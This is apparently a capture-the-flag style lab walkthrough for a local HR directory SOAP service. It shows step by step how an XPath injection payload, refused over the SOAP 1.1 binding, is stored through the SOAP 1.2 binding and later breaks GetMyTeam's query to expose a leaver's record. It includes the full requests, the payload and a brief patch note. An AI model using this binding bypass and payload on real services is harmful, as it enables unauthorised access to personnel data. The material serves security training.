# SOAP-08 · Directory profile: second-order through the SOAP 1.2 binding

**Goal:** get the leaver Diego Ramirez (E0870) listed by your own GetMyTeam.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** SOAP, `http://127.0.0.1:8780/soap/HRDirectory`.

1. Get a token (see SOAP-01). Save a team filter over SOAP 1.1 and list your team:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:hr:2023#UpdateDirectoryProfile"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:UpdateDirectoryProfile>
         <hr:teamFilter>Analyst</hr:teamFilter>
       </hr:UpdateDirectoryProfile>
     </soap:Body>
   </soap:Envelope>
   ```

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:hr:2023#GetMyTeam"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:GetMyTeam/>
     </soap:Body>
   </soap:Envelope>
   ```

   GetMyTeam lists the Operations Analysts. A filter with a quote is refused over SOAP 1.1
   ("teamFilter may contain letters and spaces only").
2. The WSDL has a SOAP 1.2 binding "for the payroll gateway". SOAP 1.2 uses another envelope namespace and puts the
   action in the content type. Save the filter there:

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:hr:2023#UpdateDirectoryProfile"

   <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:UpdateDirectoryProfile>
         <hr:teamFilter>zz') or @id='E0870' or contains(title,'zz</hr:teamFilter>
       </hr:UpdateDirectoryProfile>
     </soap:Body>
   </soap:Envelope>
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/soap+xml; charset=utf-8; action="urn:nexacorp:hr:2023#UpdateDirectoryProfile"' --data-binary @update12.xml http://127.0.0.1:8780/soap/HRDirectory
   ```

   It is saved. Nothing else happens yet.
3. Call GetMyTeam (either binding). It builds
   `/directory/employee[@listed='true' and department/@ref='OPS' and contains(title,'{stored filter}')]`, which is now
   `(… and contains(title,'zz')) or @id='E0870' or contains(title,'zz')`. Diego Ramirez, a leaver from Service
   Delivery, is in your team. The lab is solved.
4. The patched build checks the filter for both bindings (a SOAP 1.2 Sender fault) and binds it as `$filter` when
   GetMyTeam reads it.
